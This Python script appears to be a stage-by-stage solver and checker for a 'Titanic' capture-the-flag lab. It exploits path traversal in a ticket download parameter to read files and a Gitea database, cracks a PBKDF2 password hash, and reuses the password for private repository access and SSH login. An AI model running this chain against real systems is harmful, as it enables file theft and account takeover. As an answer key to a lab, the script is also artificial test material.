from __future__ import annotations

import base64
import hashlib
import os
import pathlib
import re
import sqlite3
import subprocess
import tempfile
from urllib.parse import parse_qs, urlparse

import requests

TARGET = os.environ.get("TARGET_URL", "http://titanic-target")
SSH_HOST = os.environ.get("TARGET_HOST", urlparse(TARGET).hostname or "titanic-target")
EXPECTED_ARCHIVE = os.environ["EXPECTED_ARCHIVE_FLAG"]
EXPECTED_GITEA = os.environ["EXPECTED_GITEA_FLAG"]
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
STAGE = os.environ.get("TITANIC_STAGE", "linux")
if STAGE not in {"booking", "engineering", "web", "linux"}:
    raise SystemExit("TITANIC_STAGE must be booking, engineering, web or linux")
CANDIDATES = ["password", "developer", "titanic", "25282528"]
SSH_OPTS = [
    "-o", "StrictHostKeyChecking=no",
    "-o", "UserKnownHostsFile=/dev/null",
    "-o", "LogLevel=ERROR",
    "-o", "ConnectTimeout=5",
    "-o", "PreferredAuthentications=password",
    "-o", "PubkeyAuthentication=no",
]


def run(cmd, timeout=20):
    return subprocess.run(
        cmd, capture_output=True, text=True, timeout=timeout, check=True
    )


def read_gitea_content(http, dev_headers, path, auth=None):
    response = http.get(
        TARGET + "/api/v1/repos/developer/" + path,
        headers=dev_headers,
        auth=auth,
        timeout=10,
    )
    assert response.status_code == 200, "Gitea content API request failed: " + path
    payload = response.json()
    assert payload.get("encoding") == "base64" and payload.get("content")
    return base64.b64decode(payload["content"]).decode("utf-8")


def main():
    http = requests.Session()
    public = {"Host": urlparse(TARGET).netloc}
    dev = {"Host": "dev.titanic.trytopwn.test"}

    home = http.get(TARGET + "/", headers=public, timeout=10)
    assert home.status_code == 200 and "Titanic Ocean Lines" in home.text

    booking = http.post(
        TARGET + "/book",
        headers=public,
        data={
            "name": "CI Passenger",
            "email": "passenger@example.test",
            "phone": "+1 555 010 2026",
            "date": "2027-06-18",
            "cabin": "Ocean View",
        },
        allow_redirects=False,
        timeout=10,
    )
    assert booking.status_code == 302 and "/download?ticket=" in booking.headers.get("Location", "")
    ticket_name = parse_qs(urlparse(booking.headers["Location"]).query)["ticket"][0]
    ticket = http.get(
        TARGET + "/download",
        headers=public,
        params={"ticket": ticket_name},
        timeout=10,
    )
    assert ticket.status_code == 200 and ticket.json()["email"] == "passenger@example.test"

    invalid = http.post(
        TARGET + "/book",
        headers=public,
        data={
            "name": "Invalid",
            "email": "bad",
            "phone": "12345678",
            "date": "2027-06-18",
            "cabin": "Standard",
        },
        timeout=10,
    )
    assert invalid.status_code == 400 and "valid email" in invalid.text.lower()
    print("PASS: normal booking validation, ticket creation and download", flush=True)

    assert http.get(
        TARGET + "/explore/repos", headers=dev, allow_redirects=False, timeout=10
    ).status_code in (200, 302)
    for repository in ("flask-app", "docker-config"):
        assert http.get(
            TARGET + "/developer/" + repository,
            headers=dev,
            allow_redirects=False,
            timeout=10,
        ).status_code == 200

    deployment = read_gitea_content(
        http, dev, "docker-config/contents/backup/booking-export.env.example?ref=main"
    )
    match = re.search(r"(?m)^BOOKING_ARCHIVE_PATH=(.+)$", deployment)
    assert match, "public deployment sample does not identify the archive"
    archive_path = match.group(1).strip()
    assert archive_path == "/var/backups/titanic/booking-archive.json"

    archive_response = http.get(
        TARGET + "/download",
        headers=public,
        params={"ticket": archive_path},
        timeout=10,
    )
    assert archive_response.status_code == 200, "booking archive was not readable through the real download path"
    archive = archive_response.json()
    references = [
        item.get("reconciliation_reference")
        for item in archive.get("bookings", [])
    ]
    assert EXPECTED_ARCHIVE in references, "Archive Flag differs from the immutable release Manifest"
    assert http.get(
        TARGET + "/booking-archive.json", headers=public, timeout=10
    ).status_code == 404
    print("PASS: public deployment metadata -> protected booking archive -> exact Archive Flag", flush=True)
    if STAGE == "booking":
        print("PASS: booking Challenge completed from a fresh target instance", flush=True)
        return

    for protected_path in (
        "/opt/titanic/flags/archive.txt",
        "/opt/titanic/flags/gitea.txt",
        "/opt/titanic/flags/user.txt",
        "/opt/titanic/flags/root.txt",
        "/root/root.txt",
    ):
        protected = http.get(
            TARGET + "/download",
            headers=public,
            params={"ticket": protected_path},
            timeout=10,
        )
        assert protected.status_code != 200, "Web process can read a protected Flag source: " + protected_path

    database = http.get(
        TARGET + "/download",
        headers=public,
        params={"ticket": "/home/developer/gitea/data/gitea/gitea.db"},
        timeout=15,
    )
    assert database.status_code == 200 and database.content[:16] == b"SQLite format 3\x00"

    with tempfile.NamedTemporaryFile(prefix="titanic-gitea-", suffix=".db") as handle:
        handle.write(database.content)
        handle.flush()
        connection = sqlite3.connect(handle.name)
        row = connection.execute(
            "SELECT passwd,salt,passwd_hash_algo FROM user WHERE lower_name='developer'"
        ).fetchone()
        connection.close()

    assert row and row[2].startswith("pbkdf2$")
    _, iterations, key_length = row[2].split("$")
    recovered = None
    for candidate in CANDIDATES:
        digest = hashlib.pbkdf2_hmac(
            "sha256",
            candidate.encode(),
            bytes.fromhex(row[1]),
            int(iterations),
            dklen=int(key_length),
        ).hex()
        if digest == row[0]:
            recovered = candidate
            break
    assert recovered == "25282528", "Gitea PBKDF2 offline recovery failed"

    anonymous = http.get(
        TARGET + "/api/v1/repos/developer/ops-runbook",
        headers=dev,
        timeout=10,
    )
    assert anonymous.status_code in (401, 403, 404), "private Gitea repository is visible anonymously"

    metadata = http.get(
        TARGET + "/api/v1/repos/developer/ops-runbook",
        headers=dev,
        auth=("developer", recovered),
        timeout=10,
    )
    assert metadata.status_code == 200 and metadata.json().get("private") is True

    runbook = read_gitea_content(
        http,
        dev,
        "ops-runbook/contents/runbooks/incident-response.md?ref=main",
        auth=("developer", recovered),
    )
    assert EXPECTED_GITEA in runbook, "private repository Flag differs from the immutable release Manifest"

    private_git_object = http.get(
        TARGET + "/download",
        headers=public,
        params={
            "ticket": "/home/developer/gitea/data/git/repositories/developer/ops-runbook.git/HEAD"
        },
        timeout=10,
    )
    assert private_git_object.status_code != 200, "www-data bypassed Gitea authorization through the Git filesystem"
    print("PASS: live SQLite -> PBKDF2 recovery -> authenticated private Gitea -> exact Gitea Flag", flush=True)
    if STAGE == "engineering":
        print("PASS: engineering Challenge completed from a fresh target instance", flush=True)
        return

    state = pathlib.Path("/state")
    if state.is_dir():
        credential = state / "developer-password"
        credential.write_text(recovered + "\n", encoding="utf-8")
        credential.chmod(0o600)

    ssh = run([
        "sshpass", "-p", recovered, "ssh", *SSH_OPTS,
        f"developer@{SSH_HOST}", "cat /home/developer/user.txt",
    ])
    assert ssh.stdout.strip() == EXPECTED_USER
    print("PASS: recovered credential authenticates over SSH and retrieves exact User Flag", flush=True)
    if STAGE == "web":
        print("PASS: Developer Challenge completed from a fresh target instance", flush=True)
        return

    version = run([
        "sshpass", "-p", recovered, "ssh", *SSH_OPTS,
        f"developer@{SSH_HOST}", "/usr/bin/magick --version",
    ])
    assert "ImageMagick 7.1.1-35" in version.stdout
    print("PASS: official ImageMagick AppImage root-stage prerequisite", flush=True)


if __name__ == "__main__":
    main()
